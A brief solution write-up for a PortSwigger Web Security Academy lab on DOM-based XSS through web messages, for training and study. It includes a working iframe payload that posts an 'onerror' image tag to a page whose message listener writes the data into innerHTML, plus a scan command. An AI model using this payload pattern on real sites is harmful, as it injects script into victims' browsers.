# DOM XSS using web messages

https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages

## Exploit

1. `python -m lib.dom.scan <lab-url>` — identify the source and sink.
2. Store this on the exploit server and Deliver to victim:
   ```
   <iframe src="<lab-url>/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')"></iframe>
   ```
3. The listener writes `e.data` into `innerHTML` → `print()` fires; the lab is solved.
